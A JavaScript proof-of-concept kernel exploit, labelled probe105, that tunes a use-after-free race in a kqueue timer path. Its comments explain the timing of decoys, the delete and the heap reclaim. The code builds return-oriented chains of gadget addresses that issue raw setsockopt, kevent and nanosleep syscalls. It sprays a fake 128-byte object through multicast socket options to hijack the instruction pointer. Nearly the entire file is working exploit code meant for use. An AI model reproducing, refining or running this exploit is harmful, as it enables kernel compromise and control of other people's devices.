// probe105 — hrt expiry race, tuned: 64 decoys, delete at 1.05 ms.
//
// probe104 (16 decoys, 1.2 ms sleep) returned clean: by the time EV_DELETE ran,
// the worker had already drained the small decoy backlog and run the victim's
// task on the live objects.
//
// This version builds a much deeper taskqueue backlog (64 decoys, victim
// attached last) and deletes at 1.05 ms, i.e. ~50 us after the victim's 1 ms
// callout fires. The worker should still be processing decoy tasks when the
// hook is freed, and the 128-byte kss reclaim should be in place when the
// worker reaches the victim's task -> ta_func = 0xffffffffdeadbeef.
//
// WARNING: panic-prone. A panic whose RIP is 0xffffffffdeadbeef is controlled
// RIP; any other fault is the plain UAF; a clean return means the window was
// missed.
const P105_IFINDEX = 1;
const P105_VICTIM = 0x4300;
const P105_DECOYS = 64;
const P105_CANARY = 0xffffffffdeadbeefn;
const P105_ARG = 0x4141414141414141n;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const backing = native_context.stage.backing;
  const SOCK = b + 0x1bb10;
  const KQUEUE = b + 0x1d2d0;
  const KEVENT = b + 0x1b4b0;
  const MOV_EDI = native_context.module + 0x25b5a51;

  const ts = malloc(16);
  write64(ts, 0);
  write64(ts + 8, 1000000); // 1 ms timer

  const tsSleep = malloc(16);
  write64(tsSleep, 0);
  write64(tsSleep + 8, 1050000); // 1.05 ms

  const tsTail = malloc(16);
  write64(tsTail, 0);
  write64(tsTail + 8, 5000000);

  const fake = malloc(128);
  for (let i = 0; i < 128; i++) write8(fake + i, 0);
  write8(fake, 0x10);
  write8(fake + 1, 2);
  write16(fake + 2, 0);
  write32(fake + 4, 0x0100007f);
  write64(fake + 0x30, P105_CANARY);
  write64(fake + 0x38, P105_ARG);
  write64(fake + 0x48, 0);
  write64(fake + 0x50, 0);
  write64(fake + 0x58, P105_CANARY);
  write64(fake + 0x60, P105_ARG);

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;

  const sockSlot = (() => {
    const slot = nextSlot();
    calls.push({ address: SOCK, args: [2, 2, 0], tag: 'sock4' });
    return slot;
  })();

  const rawSetsockopt = (optname, value, length, tag) => {
    const self = nextSlot();
    calls.push({
      raw: [
        t.pop_rax, 105,
        t.pop_rdi, sockSlot,
        MOV_EDI,
        t.pop_rsi, 0,
        t.pop_rdx, optname,
        t.pop_rcx, value,
        t.pop_r8, length,
        t.pop_r9, 0,
        t.syscall_wrapper,
        t.pop_rdi, self,
        t.store_rax,
      ],
      tag,
    });
  };

  const groups = [0x010101e8, 0x020101e8, 0x030101e8];
  const msf = [];
  for (const group of groups) {
    const gr = malloc(0x88);
    for (let i = 0; i < 0x88; i++) write8(gr + i, 0);
    write32(gr, P105_IFINDEX);
    write8(gr + 8, 0x10);
    write8(gr + 9, 2);
    write16(gr + 10, 0);
    write32(gr + 12, group);
    rawSetsockopt(0x800050, gr, 0x88, 'join');

    const m = malloc(0x98);
    for (let i = 0; i < 0x98; i++) write8(m + i, 0);
    write32(m, P105_IFINDEX);
    write32(m + 4, 1);
    write32(m + 8, 1);
    write8(m + 0x10, 0x10);
    write8(m + 0x11, 2);
    write16(m + 0x12, 0);
    write32(m + 0x14, group);
    write64(m + 0x90, fake);
    msf.push(m);
  }

  const kqSlot = (() => {
    const slot = nextSlot();
    calls.push({ address: KQUEUE, args: [], tag: 'kq' });
    return slot;
  })();

  const entries = P105_DECOYS + 1;
  const ch = malloc(entries * 0x20);
  for (let i = 0; i < entries; i++) {
    const p = ch + i * 0x20;
    write64(p, i === entries - 1 ? P105_VICTIM : 0x5000 + i);
    write16(p + 8, -15);
    write16(p + 10, 0x11);
    write32(p + 12, 0);
    write64(p + 16, ts);
    write64(p + 24, 0);
  }

  const rawKevent = (change, nchanges, tag) => {
    const self = nextSlot();
    calls.push({
      raw: [
        t.pop_rax, 363,
        t.pop_rdi, kqSlot,
        MOV_EDI,
        t.pop_rsi, change,
        t.pop_rdx, nchanges,
        t.pop_rcx, 0,
        t.pop_r8, 0,
        t.pop_r9, 0,
        KEVENT,
        t.pop_rdi, self,
        t.store_rax,
      ],
      tag,
    });
  };

  rawKevent(ch, entries, 'arm');
  calls.push({ rax: 240, address: t.syscall_wrapper, args: [tsSleep, 0, 0, 0, 0, 0], tag: 'sleep1.05ms' });

  const del = malloc(0x20);
  write64(del, P105_VICTIM);
  write16(del + 8, -15);
  write16(del + 10, 0x2);
  write32(del + 12, 0);
  write64(del + 16, 0);
  write64(del + 24, 0);
  rawKevent(del, 1, 'del');

  for (let i = 0; i < msf.length; i++) rawSetsockopt(0x80004a, msf[i], 0x98, 'msf' + (i + 1));

  calls.push({ rax: 240, address: t.syscall_wrapper, args: [tsTail, 0, 0, 0, 0, 0], tag: 'sleep5ms' });
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [];
  return calls;
}
